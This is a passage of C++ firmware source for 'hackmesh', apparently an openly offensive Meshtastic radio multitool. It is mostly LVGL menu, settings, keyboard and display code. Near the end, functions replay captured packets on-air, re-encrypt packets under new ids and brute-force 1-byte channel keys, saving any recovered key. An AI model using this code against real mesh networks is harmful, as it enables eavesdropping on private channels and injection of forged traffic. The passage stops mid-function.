    if (i < 5) { s_sleepMs = o[i]; sleepMsSave(); }
  }, LV_EVENT_VALUE_CHANGED, NULL);
  focusable(dd);
#if defined(KB_BL_PIN)
  addBtn(page, "Keyboard light", [](lv_event_t *) { toggleKbBacklight(); });  // T-Pager GPIO46 LED
#endif
#if defined(BOARD_HAS_GT911)
  addBtn(page, "Calibrate touch", doTouchCalibrate);
#endif
  addBack(page, settingsBackCb);
}
// Settings > Sound - mute, output routing, volume.
static void openSound(lv_event_t *) {
  s_setFocus = 2;  // "Sound" in the Settings menu
  page = newPage("Sound");
  // Mute the DF tone / speaker (T-Deck plays to its speaker; T-Pager to headphones).
  switchRow(page, "Mute audio", audioMuted(), [](lv_event_t *e) {
    audioSetMute(lv_obj_has_state(lv_event_get_target(e), LV_STATE_CHECKED));
  });
#if defined(BOARD_HAS_ES8311)
  switchRow(page, "Speaker out (not headphones)", audioSpeaker(), [](lv_event_t *e) {
    bool on = lv_obj_has_state(lv_event_get_target(e), LV_STATE_CHECKED);
    audioSetSpeaker(on);
    Preferences p;
    if (p.begin("hm-scr", false)) { p.putBool("spk", on); p.end(); }
  });
#endif
  // Volume 1..100 - beeps a test tone at the new level on every change.
  s_volLbl = fieldLabel(page, "");
  lv_label_set_text_fmt(s_volLbl, "Volume: %d", audioVolume());
  lv_obj_t *vol = lv_slider_create(page);
  lv_slider_set_range(vol, 1, 100);
  lv_slider_set_value(vol, audioVolume(), LV_ANIM_OFF);
  lv_obj_set_width(vol, LV_PCT(100));  // slider: full width but NOT the card row style
  lv_obj_add_event_cb(vol, volSliderCb, LV_EVENT_VALUE_CHANGED, NULL);
  focusable(vol);
  addBack(page, settingsBackCb);
}
// Settings > System - device info, UI mode, NVS backup/restore, power. Flat: the
// power actions used to sit 4 levels deep (Settings>System>Maintenance>Shutdown).
static void openSystem(lv_event_t *) {
  s_setFocus = 5;  // "System" in the Settings menu
  page = newPage("System");
  addBtn(page, "Device info", openSysRes);
  // Simplified (default) hides raw channel hash + key on attack/tool pages.
  switchRow(page, "Advanced mode", s_advanced, [](lv_event_t *e) {
    s_advanced = lv_obj_has_state(lv_event_get_target(e), LV_STATE_CHECKED);
    advancedSave();
  });
  addBtn(page, "Backup NVS to SD", [](lv_event_t *) {
    if (!sdcapPresent()) { screenNotify("no SD card", true); return; }
    controlPostBody(CMD_NVS_BACKUP, nullptr, 0);
    screenNotify("backup queued - watch Log", false);  // the result logs on the loop task
  });
  addBtn(page, "Restore NVS from SD", [](lv_event_t *) {
    if (!sdcapPresent()) { screenNotify("no SD card", true); return; }
    confirmModal(LV_SYMBOL_WARNING " Restore NVS from SD?\nOverwrites identity, keys, channels, WiFi + radio config.",
                 [](lv_event_t *) {
                   controlPostBody(CMD_NVS_RESTORE, nullptr, 0);
                   screenNotify("restore queued - watch Log", false);
                 });
  });
  addBtn(page, "PA carrier test (3s)", [](lv_event_t *) { radioCwTest(3000); screenNotify("TX carrier 3s — watch SDR / a node's RSSI", false); });
  addBtn(page, "Reboot", [](lv_event_t *) {
    confirmModal(LV_SYMBOL_WARNING " Reboot?\nRestarts the device.",
                 [](lv_event_t *) { controlPostBody(CMD_REBOOT, nullptr, 0); });
  });
  addBtn(page, "Shutdown", [](lv_event_t *) {
    confirmModal(LV_SYMBOL_WARNING " Shut down?\nPowers the device off.",
                 [](lv_event_t *) { controlPostBody(CMD_SHUTDOWN, nullptr, 0); });
  });
  addBack(page, settingsBackCb);
}

// Settings submenu - device-level config: networking, GPS/time, system.
static void openDisplay(lv_event_t *);
static void openSound(lv_event_t *);
static void openSystem(lv_event_t *);
// Android-style Settings hub: one list of categories, each a leaf page. (The
// Meshtastic radio/keys/channels config stays its own root item.)
static void openSettings(lv_event_t *) {
  s_rootFocus = 5;  // "Settings" in the root menu
  page = newListPage("Settings");
#if !HACKMESH_LINUX
  // Linux board: NetworkManager owns wlan0 — the firmware must not manage WiFi, so
  // the whole Networking submenu (WiFi toggle/scan/config) is hidden here.
  listItem(page, LV_SYMBOL_WIFI, "Network", openNetworking);
#endif
  listItem(page, LV_SYMBOL_IMAGE, "Display", openDisplay);
  listItem(page, LV_SYMBOL_AUDIO, "Sound", openSound);
  listItem(page, LV_SYMBOL_GPS, "GPS & Time", openTime);
  listItem(page, LV_SYMBOL_SD_CARD, "Storage", openSdCap);
  listItem(page, LV_SYMBOL_SETTINGS, "System", openSystem);
  listBack(page, onBack);
  focusIdx(s_setFocus);
}

// Boot splash: the mesh emblem + wordmark on the top layer, auto-fades into the
// UI. Overlaid above the menu (already built), so it just dissolves away.
static void splashDoneCb(lv_timer_t *t) { lv_obj_del((lv_obj_t *)t->user_data); }
static void showSplash() {
  lv_obj_t *s = lv_obj_create(lv_layer_top());
  lv_obj_remove_style_all(s);
  lv_obj_set_size(s, lv_pct(100), lv_pct(100));
  lv_obj_set_style_bg_color(s, thm(C_BG), 0);
  lv_obj_set_style_bg_opa(s, LV_OPA_COVER, 0);
  lv_obj_clear_flag(s, LV_OBJ_FLAG_SCROLLABLE);
  lv_obj_set_flex_flow(s, LV_FLEX_FLOW_COLUMN);
  lv_obj_set_flex_align(s, LV_FLEX_ALIGN_CENTER, LV_FLEX_ALIGN_CENTER, LV_FLEX_ALIGN_CENTER);
  lv_obj_set_style_pad_row(s, 2, 0);

  lv_obj_t *img = lv_img_create(s);
  lv_img_set_src(img, &hm_splash);
  // The emblem (200x160) + title (33) + sub (19) + board (19) = 231 px of splash
  // content - the T-Pager's rotated 222 px height clips the last line at the
  // bottom. Shrink the emblem on short displays so everything fits.
  { int H = gfx.height();
    if (231 > H - 8) {
      int zoom = (H - 8 - 71) * 256 / 160;  // 256 = 100%; 71 = the three text lines
      if (zoom < 128) zoom = 128;           // never below 50%
      lv_img_set_zoom(img, zoom);
    } }

  lv_obj_t *title = lv_label_create(s);
  lv_label_set_text(title, "hackmesh");
  lv_obj_set_style_text_font(title, &hm_font_big, 0);
  lv_obj_set_style_text_color(title, thm(C_ACCENT), 0);

  lv_obj_t *sub = lv_label_create(s);  // ASCII only - the font has no U+00B7 dot
  lv_label_set_text(sub, "Meshtastic multitool");
  lv_obj_set_style_text_color(sub, thm(C_ACCENT2), 0);
  lv_obj_t *board = lv_label_create(s);
  lv_label_set_text(board, BOARD_NAME);
  lv_obj_set_style_text_color(board, thm(C_MUTED), 0);

  lv_obj_fade_out(s, 450, 1400);  // hold ~1.4s, then dissolve over 0.45s
  lv_timer_t *t = lv_timer_create(splashDoneCb, 1900, s);
  lv_timer_set_repeat_count(t, 1);  // one-shot: delete the splash, then self-remove
}

#if HACKMESH_LINUX
// ---- Native Cardputer keyboard (evdev /dev/input/event3) --------------------
// Drives the LVGL KEYPAD indev with the firmware's context-aware mapping
// (translateKey): BOTH arrow keys AND vim hjkl navigate; printable keys type
// inside text fields; arrows / h-l adjust the focused dropdown/roller/slider;
// Backspace walks back out of lists/edit-mode/pages. One key per read cycle
// (press one cycle, release the next) mirrors the firmware's hardware-FIFO cb.
#include <linux/input.h>
#include <fcntl.h>
#include <unistd.h>
static int s_kbFd = -1;
static bool s_kbShift = false;
// US-QWERTY: Linux keycode -> ASCII, by shift layer. 0 = not a printable key.
static unsigned char linuxKeyAscii(uint16_t code, bool shift) {
  switch (code) {
    case KEY_A: return shift?'A':'a';   case KEY_B: return shift?'B':'b';
    case KEY_C: return shift?'C':'c';   case KEY_D: return shift?'D':'d';
    case KEY_E: return shift?'E':'e';   case KEY_F: return shift?'F':'f';
    case KEY_G: return shift?'G':'g';   case KEY_H: return shift?'H':'h';
    case KEY_I: return shift?'I':'i';   case KEY_J: return shift?'J':'j';
    case KEY_K: return shift?'K':'k';   case KEY_L: return shift?'L':'l';
    case KEY_M: return shift?'M':'m';   case KEY_N: return shift?'N':'n';
    case KEY_O: return shift?'O':'o';   case KEY_P: return shift?'P':'p';
    case KEY_Q: return shift?'Q':'q';   case KEY_R: return shift?'R':'r';
    case KEY_S: return shift?'S':'s';   case KEY_T: return shift?'T':'t';
    case KEY_U: return shift?'U':'u';   case KEY_V: return shift?'V':'v';
    case KEY_W: return shift?'W':'w';   case KEY_X: return shift?'X':'x';
    case KEY_Y: return shift?'Y':'y';   case KEY_Z: return shift?'Z':'z';
    case KEY_1: return shift?'!':'1';   case KEY_2: return shift?'@':'2';
    case KEY_3: return shift?'#':'3';   case KEY_4: return shift?'$':'4';
    case KEY_5: return shift?'%':'5';   case KEY_6: return shift?'^':'6';
    case KEY_7: return shift?'&':'7';   case KEY_8: return shift?'*':'8';
    case KEY_9: return shift?'(':'9';   case KEY_0: return shift?')':'0';
    case KEY_SPACE:      return ' ';
    case KEY_MINUS:      return shift?'_':'-';   case KEY_EQUAL:      return shift?'+':'=';
    case KEY_LEFTBRACE:  return shift?'{':'[';   case KEY_RIGHTBRACE: return shift?'}':']';
    case KEY_BACKSLASH:  return shift?'|':'\\';  case KEY_SEMICOLON:  return shift?':':';';
    case KEY_APOSTROPHE: return shift?'"':'\'';  case KEY_GRAVE:      return shift?'~':'`';
    case KEY_COMMA:      return shift?'<':',';   case KEY_DOT:        return shift?'>':'.';
    case KEY_SLASH:      return shift?'?':'/';
    default: return 0;
  }
}
// Explicit edit mode (desktop-style): a text field types ONLY after you ENTER
// it; otherwise every key navigates. s_kbEditTa holds the textarea being edited
// (null = not editing); focus moving off it ends editing. Keeps hjkl/arrows as
// navigation in menus, so you can always scroll PAST a field or dropdown.
static lv_obj_t *s_kbEditTa = nullptr;
static void linuxKbReadCb(lv_indev_drv_t *, lv_indev_data_t *data) {
  if (webKeyService(data)) return;  // web-injected keys (dashboard) take priority
  if (s_kbFd < 0) s_kbFd = open("/dev/input/event3", O_RDONLY | O_NONBLOCK | O_CLOEXEC);
  struct input_event ev;
  while (s_kbFd >= 0 && read(s_kbFd, &ev, sizeof ev) == (ssize_t)sizeof ev) {
    if (ev.type != EV_KEY) continue;
    if (ev.code == KEY_LEFTSHIFT || ev.code == KEY_RIGHTSHIFT) { s_kbShift = ev.value != 0; continue; }
    if (ev.value != 1) continue;  // key-down edges only
    if (screenWake()) { kbKey = 0; kbPressed = false; break; }  // asleep: key only wakes
    if (bingoOverlay) { bingoTryDismiss(); kbKey = 0; kbPressed = false; break; }
    lv_obj_t *foc = kbFocused();
    if (foc != s_kbEditTa) s_kbEditTa = nullptr;  // focus moved -> leave edit mode
    bool isTa = foc && lv_obj_check_type(foc, &lv_textarea_class);
    bool editing = isTa && s_kbEditTa == foc;
    // Route UP/DOWN to the widget only when it is actively taking input: an OPEN
    // dropdown (change option) or a text field being edited (cursor). Otherwise
    // UP/DOWN navigate, so a CLOSED dropdown can be scrolled past.
    bool ddOpen = foc && lv_obj_check_type(foc, &lv_dropdown_class) && lv_dropdown_is_open(foc);
    bool arrowToWidget = ddOpen || editing;
    uint32_t key = 0;
    switch (ev.code) {
      case KEY_UP:    key = arrowToWidget ? LV_KEY_UP   : (s_kbEditTa = nullptr, LV_KEY_PREV); break;
      case KEY_DOWN:  key = arrowToWidget ? LV_KEY_DOWN : (s_kbEditTa = nullptr, LV_KEY_NEXT); break;
      case KEY_TAB:   key = LV_KEY_NEXT; s_kbEditTa = nullptr; break;
      case KEY_LEFT:  key = LV_KEY_LEFT;  break;  // adjust dropdown/slider / move cursor
      case KEY_RIGHT: key = LV_KEY_RIGHT; break;
      case KEY_ENTER:
      case KEY_KPENTER:
        if (isTa) {  // text field: ENTER toggles edit mode (then letters type)
          if (editing) { s_kbEditTa = nullptr; key = LV_KEY_NEXT; }  // commit + move on
          else { s_kbEditTa = foc; key = 0; }                        // start editing
        } else {
          key = LV_KEY_ENTER;  // dropdown opens/applies; button activates
        }
        break;
      case KEY_ESC:
        if (editing) { s_kbEditTa = nullptr; key = 0; }  // leave the field (no delete)
        else if (kbDropdownOpen()) key = LV_KEY_ESC;     // close the open list, not the page
        else if (kbExitEditing()) key = 0;               // step out of a focused log
        else { backReq = true; key = 0; }                // go back one level
        break;
      case KEY_BACKSPACE:
        if (editing) key = LV_KEY_BACKSPACE;             // delete a char
        else if (kbDropdownOpen()) key = LV_KEY_ESC;
        else if (kbExitEditing()) key = 0;
        else { backReq = true; key = 0; }                // go back one level
        break;
      default: {
        unsigned char c = linuxKeyAscii(ev.code, s_kbShift);
        if (editing) {
          key = c ? c : 0;  // type the character into the field
        } else if (c == QUICK_KEY) {
          if (!s_locked) openQuick(nullptr);
          key = 0;
        } else {  // vim navigation when NOT editing a field
          switch (c) {
            case 'h': key = LV_KEY_LEFT; break;
            case 'j': key = LV_KEY_NEXT; s_kbEditTa = nullptr; break;
            case 'k': key = LV_KEY_PREV; s_kbEditTa = nullptr; break;
            case 'l': key = LV_KEY_RIGHT; break;
            default:  key = 0; break;
          }
        }
      }
    }
    kbKey = key;
    kbPressed = key != 0;
    data->key = kbKey;
    data->state = kbPressed ? LV_INDEV_STATE_PRESSED : LV_INDEV_STATE_RELEASED;
    return;  // one key per cycle; the rest stays buffered for the next read
  }
  kbPressed = false;  // no fresh key -> release the previous one
  data->key = kbKey;
  data->state = LV_INDEV_STATE_RELEASED;
}
#endif  // HACKMESH_LINUX

void screenBegin() {
#if HACKMESH_LINUX
  // Linux board: input comes from evdev (one KEYPAD indev registered below);
  // no Arduino pins, no encoder/trackball/TCA8418 matrix.
#else
#if defined(BOARD_HAS_TRACKBALL)
  // Trackball: 4 direction lines + centre press, all active-low with pulls. Each
  // FALLING edge is one nav step (up/left = prev, down/right = next).
  pinMode(TB_UP, INPUT_PULLUP);
  pinMode(TB_DOWN, INPUT_PULLUP);
  pinMode(TB_LEFT, INPUT_PULLUP);
  pinMode(TB_RIGHT, INPUT_PULLUP);
  pinMode(ROTARY_PRESS, INPUT_PULLUP);  // trackball centre button (TB_PRESS = GPIO0)
  attachInterrupt(digitalPinToInterrupt(TB_UP), tbPrevISR, FALLING);
  attachInterrupt(digitalPinToInterrupt(TB_LEFT), tbPrevISR, FALLING);
  attachInterrupt(digitalPinToInterrupt(TB_DOWN), tbNextISR, FALLING);
  attachInterrupt(digitalPinToInterrupt(TB_RIGHT), tbNextISR, FALLING);
  // I2C (keyboard MCU + GT911 touch) is already begun by powerBegin() on the
  // board.h pins — a second Wire.begin() here just logs "bus already initialized".
#else
  pinMode(ROTARY_A, INPUT_PULLUP);
  pinMode(ROTARY_B, INPUT_PULLUP);
  pinMode(ROTARY_PRESS, INPUT_PULLUP);
  pinMode(USR_BTN, INPUT_PULLUP);  // USR1 quick-menu button (polled in screenService)
  // Decode the encoder on pin-change interrupts (not polled in the LVGL cb) so
  // fast turns don't drop quadrature edges.
  attachInterrupt(digitalPinToInterrupt(ROTARY_A), encISR, CHANGE);
  attachInterrupt(digitalPinToInterrupt(ROTARY_B), encISR, CHANGE);
  // I2C is already begun by powerBegin() on the board.h pins — don't re-begin.
#endif
  kbBegin();
#endif  // !HACKMESH_LINUX

#if HACKMESH_LINUX
  fbdev_init();  // open /dev/fb0 (the lv_drivers framebuffer display)
#else
  gfx.init();
#endif
  brightnessLoad();
  chatSeedFromPrimary();  // seed chat/BINGO-beacon channel from the first stored channel NOW,
                          // not lazily on first chat-page open (else the beacon TXes on 0x08)
  // Seed the BINGO history ring from the SD log (sdcapBegin ran before uiBegin),
  // so the recent-BINGOs list survives a reboot.
  if (sdcapPresent()) {
    static char tail[BINGO_HIST][64];  // static: off the 8 KB UI-task stack
    int n = sdcapTail("/bingo.log", tail, BINGO_HIST);
    for (int i = 0; i < n; i++) bingoHistAdd(tail[i]);
  }
#if !HACKMESH_LINUX
  gfx.setBrightness(s_brightness);
#endif
  s_lastInputMs = millis();  // start the auto-sleep idle timer from UI init
  { Preferences pn; if (pn.begin("hm-net", true)) { s_wifiOn = pn.getBool("on", true); pn.end(); } }  // UI reflects persisted WiFi state
  { Preferences p; if (p.begin("hm-scr", true)) { audioSetVolume(p.getUChar("vol", 60)); audioSetSpeaker(p.getBool("spk", false)); p.end(); } }
#if defined(BOARD_HAS_GT911)
  // Restore a saved GT911 touch calibration (if the user ran "Calibrate touch").
  { Preferences p; if (p.begin("hm-scr", true)) {
      uint16_t cal[8];
      if (p.getBytes("touchcal", cal, sizeof(cal)) == sizeof(cal)) gfx.setTouchCalibrate(cal);
      p.end(); } }
#endif
#if defined(KB_BL_PIN)
  // Keyboard LED PWM (KB_BL_PIN). On the T-Deck GPIO46 is a
  // strapping pin and the keyboard has its own MCU-driven backlight - don't
  // attach LEDC to it.
  ledcAttach(KB_BL_PIN, 1000, 8);  // keyboard LED backlight (PWM), restore persisted level
  { Preferences kp; if (kp.begin("hm-scr", true)) { s_kbBright = kp.getUChar("kbbl", 0); kp.end(); } }
  ledcWrite(KB_BL_PIN, s_kbBright);
#endif
#if HACKMESH_LINUX
  int W = 320, H = 170;  // CardputerZero panel (lv_drivers reads the real fb geometry)
#else
  int W = gfx.width(), H = gfx.height();
#endif
  const int lines = 40;
  buf1 = (lv_color_t *)heap_caps_malloc(W * lines * sizeof(lv_color_t),
                                        MALLOC_CAP_SPIRAM | MALLOC_CAP_8BIT);
  if (!buf1) buf1 = (lv_color_t *)malloc(W * lines * sizeof(lv_color_t));
  // Screen-mirror buffers for /api/screen (web dashboard live view): shadow
  // (flush target), snap (stable serve copy), rle (compressed wire frame).
  s_shadow = (uint16_t *)heap_caps_malloc((size_t)W * H * 2, MALLOC_CAP_SPIRAM | MALLOC_CAP_8BIT);
  if (!s_shadow) s_shadow = (uint16_t *)malloc((size_t)W * H * 2);
  s_snap = (uint16_t *)heap_caps_malloc((size_t)W * H * 2, MALLOC_CAP_SPIRAM | MALLOC_CAP_8BIT);
  s_rle = (uint8_t *)heap_caps_malloc((size_t)W * H * 2 + (size_t)W * H * 2 / 128 + 16,
                                      MALLOC_CAP_SPIRAM | MALLOC_CAP_8BIT);
  if (s_shadow && s_snap && s_rle) {
    s_shadowW = W; s_shadowH = H;
    s_shadowMux = xSemaphoreCreateMutex();
  } else {  // mirror is best-effort: run without it
    if (s_shadow) { free(s_shadow); s_shadow = nullptr; }
    if (s_snap) { free(s_snap); s_snap = nullptr; }
    if (s_rle) { free(s_rle); s_rle = nullptr; }
  }

  lv_init();
  lv_disp_draw_buf_init(&drawBuf, buf1, nullptr, W * lines);
  lv_disp_drv_init(&dispDrv);
  dispDrv.hor_res = W;
  dispDrv.ver_res = H;
  dispDrv.flush_cb = flushCb;
  dispDrv.draw_buf = &drawBuf;
  lv_disp_drv_register(&dispDrv);  // registers as the default disp; applyLvBaseTheme() uses it

  // LVGL default theme for widget internals (switch/slider/dropdown/containers).
  // Its dark flag follows s_lightTheme (applyLvBaseTheme); the default theme does
  // NOT set text_font on widgets (it inherits LV_FONT_DEFAULT), so the fontStyle
  // below is still needed on top.
  applyLvBaseTheme();

  // Force hm_font everywhere via the inheritable text_font style. Apply it to the
  // active screen AND the top/sys layers - dropdown lists & other popups render
  // on the top layer, not under the screen, so they'd otherwise miss the font
  // (ASCII/symbols come from Montserrat, but emoji would show as tofu).
  static lv_style_t fontStyle;
  lv_style_init(&fontStyle);
  lv_style_set_text_font(&fontStyle, &hm_font);
  lv_obj_add_style(lv_scr_act(), &fontStyle, 0);
  lv_obj_add_style(lv_layer_top(), &fontStyle, 0);
  lv_obj_add_style(lv_layer_sys(), &fontStyle, 0);

  // Shared row/focus/tile styles, from the active theme palette (stylesInit is
  // re-runnable - a theme flip rebuilds them).
  stylesInit();

  group = lv_group_create();
#if HACKMESH_LINUX
  // One KEYPAD indev fed by the native Cardputer keyboard (evdev /dev/input/event3)
  // via linuxKbReadCb — the firmware's context-aware mapping (arrows + hjkl nav,
  // text entry in fields, dropdown/slider adjust, Backspace-back). s_encIndev stays
  // null — the scattered lv_indev_set_group(s_encIndev,...) calls are null-guarded.
  static lv_indev_drv_t kbDrv;
  lv_indev_drv_init(&kbDrv);
  kbDrv.type = LV_INDEV_TYPE_KEYPAD;
  kbDrv.read_cb = linuxKbReadCb;
  s_kbIndev = lv_indev_drv_register(&kbDrv);
  lv_indev_set_group(s_kbIndev, group);
#else
  static lv_indev_drv_t encDrv;
  lv_indev_drv_init(&encDrv);
  encDrv.type = LV_INDEV_TYPE_ENCODER;
  encDrv.read_cb = encReadCb;
  s_encIndev = lv_indev_drv_register(&encDrv);
  lv_indev_set_group(s_encIndev, group);
  static lv_indev_drv_t kbDrv;
  lv_indev_drv_init(&kbDrv);
  kbDrv.type = LV_INDEV_TYPE_KEYPAD;
  kbDrv.read_cb = kbReadCb;
  s_kbIndev = lv_indev_drv_register(&kbDrv);
  lv_indev_set_group(s_kbIndev, group);
#endif
#if defined(BOARD_HAS_GT911)
  static lv_indev_drv_t touchDrv;  // GT911 pointer: tap the UI directly
  lv_indev_drv_init(&touchDrv);
  touchDrv.type = LV_INDEV_TYPE_POINTER;
  touchDrv.read_cb = touchReadCb;
  lv_indev_drv_register(&touchDrv);
#endif
  // Web "touchscreen": taps from /api/screen/tap as a synthetic pointer. Its own
  // indev so it coexists with the encoder/keypad (and GT911 where present) —
  // gives even the no-touch T-Pager a tappable mirror on the dashboard.
  static lv_indev_drv_t webPtrDrv;
  lv_indev_drv_init(&webPtrDrv);
  webPtrDrv.type = LV_INDEV_TYPE_POINTER;
  webPtrDrv.read_cb = webPtrReadCb;
  lv_indev_drv_register(&webPtrDrv);

  lv_obj_t *scr = lv_scr_act();
  lv_obj_set_style_bg_color(scr, thm(C_BG), 0);
  // persistent "hackmesh" brand, with the rotating status line beside it
  titleLbl = lv_label_create(scr);
  lv_obj_set_style_text_color(titleLbl, thm(C_PINK), 0);
  lv_label_set_text(titleLbl, "hackmesh");
  lv_obj_align(titleLbl, LV_ALIGN_TOP_LEFT, 4, 2);
  statusLbl = lv_label_create(scr);
  lv_obj_set_style_text_color(statusLbl, thm(C_ACCENT2), 0);
  lv_label_set_text(statusLbl, "");
  lv_obj_align_to(statusLbl, titleLbl, LV_ALIGN_OUT_RIGHT_MID, 8, 0);
  // Unbounded status text grew rightward over the fixed rf/gps/mod/batt slots
  // (transparent bg -> overlapping glyphs smear). Ellipsize instead: reserve
  // ~120 px for the right slots and the title on the left.
  lv_label_set_long_mode(statusLbl, LV_LABEL_LONG_DOT);
  lv_obj_set_width(statusLbl, W - 4 - 70 - 8 - 120);

  // top-right battery: icon + percentage, refreshed in screenService()
  battLbl = lv_label_create(scr);
  lv_obj_set_style_text_color(battLbl, thm(C_ACCENT), 0);
  lv_label_set_text(battLbl, "");
  lv_obj_align(battLbl, LV_ALIGN_TOP_RIGHT, -4, 2);
  modLbl = lv_label_create(scr);  // keyboard modifier latch indicator, left of battery
  lv_obj_set_style_text_color(modLbl, thm(C_WARN), 0);  // orange, like the SYM key
  lv_label_set_text(modLbl, "");
  // Fixed right-anchored slots (NOT chained align_to - the labels are usually
  // empty, so relative alignment collapsed them onto the battery). Battery is ~56px.
  lv_obj_align(modLbl, LV_ALIGN_TOP_RIGHT, -62, 2);
  gpsLbl = lv_label_create(scr);  // GPS status, left of the modifier indicator
  lv_label_set_text(gpsLbl, "");
  lv_obj_align(gpsLbl, LV_ALIGN_TOP_RIGHT, -92, 2);
  rfLbl = lv_label_create(scr);   // TX/RX activity, left of GPS
  lv_label_set_text(rfLbl, "");
  lv_obj_align(rfLbl, LV_ALIGN_TOP_RIGHT, -114, 2);

  // root menu - mirrors the web tabs; each item opens a sub-page that posts the
  // same CmdType the web/serial front-ends use.
  menuList = lv_list_create(scr);
  lv_obj_set_size(menuList, W - 8, H - 24);
  lv_obj_align(menuList, LV_ALIGN_BOTTOM_MID, 0, -2);
  lv_obj_set_scroll_dir(menuList, LV_DIR_VER);  // vertical only
  // Emoji icons - all within the font's built-in ranges (0x1F300-0x1F5FF etc.).
  struct { const char *ic; const char *t; lv_event_cb_t cb; } items[] = {
      {"\U0001F9F0", "Utils", openUtils},          {"\U0001F4A5", "Attack utils", openAttack},
      {"\U0001F4E6", "Packets", openPkts},         {"\U0001F4CB", "Log", openLog},
      {"\U0001F310", "Meshtastic settings", openMesh},
      {"\U0001F6E0", "Settings", openSettings},
  };
  for (auto &it : items) {
    lv_obj_t *mi = lv_list_add_btn(menuList, it.ic, it.t);
    lv_obj_add_style(mi, &s_rowStyle, 0);  // same flat row look as sub-page buttons
    lv_obj_add_event_cb(mi, it.cb, LV_EVENT_CLICKED, NULL);
  }
  lv_obj_set_style_pad_row(menuList, 4, 0);       // even gaps between the rows
  lv_obj_set_style_bg_opa(menuList, LV_OPA_TRANSP, 0);
  lv_obj_set_style_border_width(menuList, 0, 0);
  lv_obj_set_style_pad_all(menuList, 2, 0);

  // persistent log view: Back button + the scrolling RF/LOG list (screenPush).
  logPage = lv_obj_create(scr);
  lv_obj_set_size(logPage, W - 8, H - 24);
  lv_obj_align(logPage, LV_ALIGN_BOTTOM_MID, 0, -2);
  lv_obj_set_flex_flow(logPage, LV_FLEX_FLOW_COLUMN);
  logBack = lv_btn_create(logPage);
  lv_label_set_text(lv_label_create(logBack), LV_SYMBOL_LEFT " menu");
  lv_obj_add_event_cb(logBack, onBack, LV_EVENT_CLICKED, NULL);
  logList = lv_list_create(logPage);
  lv_list_add_text(logList, "Log");  // the lib's section-header row (trim-protected)
  focusStop(lv_obj_get_child(logList, 0));  // wheel-reachable like other page titles
  lv_obj_set_width(logList, LV_PCT(100));
  lv_obj_set_flex_grow(logList, 1);
  lv_obj_set_scroll_dir(logList, LV_DIR_VER);  // vertical only

  showMenu();  // start on the menu (hides the log view)
  showSplash();  // dissolve-in boot splash on top of the freshly built menu
  // Boot jingle: a rising major arpeggio in two phrases (C5 E5 G5 C6, rest,
  // then G5 C6 E6 up to a held C7). Tables are static const - they must
  // outlive playback (the tone task reads them); note=0 is a rest.
  static const uint16_t bootNotes[] = {523, 659, 784, 1047, 0, 784, 1047, 1319, 2093};
  static const uint16_t bootDurs[]  = { 90,  90,  90,  160, 60, 100,  100,  110,  340};
  audioBegin();
  audioMelody(bootNotes, bootDurs, sizeof(bootNotes) / sizeof(bootNotes[0]));
}

// ---- packet history: RF frames live in their own ring + page, NOT the log ----
// (the store itself is declared up top, next to the other global UI state).
static uint32_t rd32le(const uint8_t *p) {
  return (uint32_t)p[0] | ((uint32_t)p[1] << 8) | ((uint32_t)p[2] << 16) | ((uint32_t)p[3] << 24);
}
static lv_obj_t *infoRow(lv_obj_t *parent, const char *txt) {
  lv_obj_t *l = lv_label_create(parent);
  lv_obj_set_width(l, LV_PCT(100));
  lv_label_set_long_mode(l, LV_LABEL_LONG_WRAP);
  lv_label_set_text(l, txt);
  focusStop(l);  // focus stop so the wheel can scroll a read-only page; not clickable
  return l;
}
// ---- packet detail: web-analyzer-style breakdown, read-only + id shuffle / ----
// ---- 1-byte bruteforce / TX replay -------------------------------------------
// The packet ring is LIVE - a busy mesh overwrites slots any second, so the
// detail view works on a SNAPSHOT taken at open; every action acts on the
// snapshot and the breakdown refreshes IN PLACE (no page teardown).
static PktEntry s_pktWork;         // snapshot of the packet under inspection
static int s_pktKey = -2;          // -2 none / -1 default / >=0 g_keys idx / -3 = s_pktBrute
static int s_pktBrute = 0;         // armed 1-byte PSK index (1..255), 0 = none
static void pktRefresh();          // defined below openPacket

static void pktBackCb(lv_event_t *) { s_pktBrute = 0; openPkts(nullptr); }  // detail -> packet list

static void pktTxCb(lv_event_t *) {  // replay the snapshot verbatim on-air
  if (!s_pktWork.pi.len) return;
  // CMD_TX_FRAME's body IS the raw frame (same convention as /api/tx) - NOT an
  // encoded Frame protobuf (that put the wrapper bytes on-air: wrong header).
  controlPostBody(CMD_TX_FRAME, s_pktWork.pi.bytes, s_pktWork.pi.len);
  screenNotify("packet queued for TX", false);
}
static void pktShuffleCb(lv_event_t *) {  // randomize packet id + re-encrypt
  PktInfo *pi = &s_pktWork.pi;
  if (pi->len < 16) return;
  if (s_pktKey == -2) { screenNotify("no key for this packet - try 1B or add the PSK in Keys", true); return; }
  uint8_t key[32];
  size_t klen;
  if (s_pktKey == -3) { uint8_t raw[1] = {(uint8_t)s_pktBrute}; klen = meshExpandKey(raw, 1, key); }  // bruteforced 1-byte PSK
  else if (s_pktKey < 0) { memcpy(key, meshDefaultKey(), 16); klen = 16; }
  else klen = meshExpandKey(g_keys.keys[s_pktKey].psk.bytes, g_keys.keys[s_pktKey].psk.size, key);
  uint32_t from = rd32le(pi->bytes + 4), oldId = rd32le(pi->bytes + 8);
  size_t elen = pi->len - 16;
  uint8_t plain[256];
  meshCrypt(key, klen, oldId, from, pi->bytes + 16, plain, elen);  // CTR: decrypt
  uint32_t newId = esp_random();
  for (int i = 0; i < 4; i++) pi->bytes[8 + i] = (newId >> (8 * i)) & 0xff;  // new id, LE
  meshCrypt(key, klen, newId, from, plain, pi->bytes + 16, elen);  // re-encrypt (new nonce)
  screenNotify("id shuffled + re-encrypted", false);
  pktRefresh();  // in-place: rebuild just the breakdown, not the page
}
// Store a recovered 1-byte index key (NVS via CMD_SET_KEYS) + notify + refresh.
// Shared by the hash-solve fast path and the full sweep below.
static void pktBruteFound(int k) {
  s_pktBrute = k;
  uint8_t raw[1] = {(uint8_t)k};
  char b64[8];
  b64encode(raw, 1, b64, sizeof(b64));  // base64, matching the key store / web UI
  char t[48];
  snprintf(t, sizeof(t), "1-byte key found: %s (added to keys)", b64);
  screenNotify(t, false);
  // A found key is a kept key: add it to the store (NVS via CMD_SET_KEYS) so
  // the keyring matches it everywhere from now on. Skip if already stored.
  hackmesh_Keys ks;
  keysGet(&ks);
  bool have = false;
  int nid = 1;
  for (int i = 0; i < (int)ks.keys_count; i++) {
    if (ks.keys[i].psk.size == 1 && ks.keys[i].psk.bytes[0] == k) have = true;
    if ((int)ks.keys[i].id >= nid) nid = ks.keys[i].id + 1;
  }
  if (!have && ks.keys_count < 16) {  // hackmesh.Keys.keys max_count
    hackmesh_Key &nk = ks.keys[ks.keys_count++];
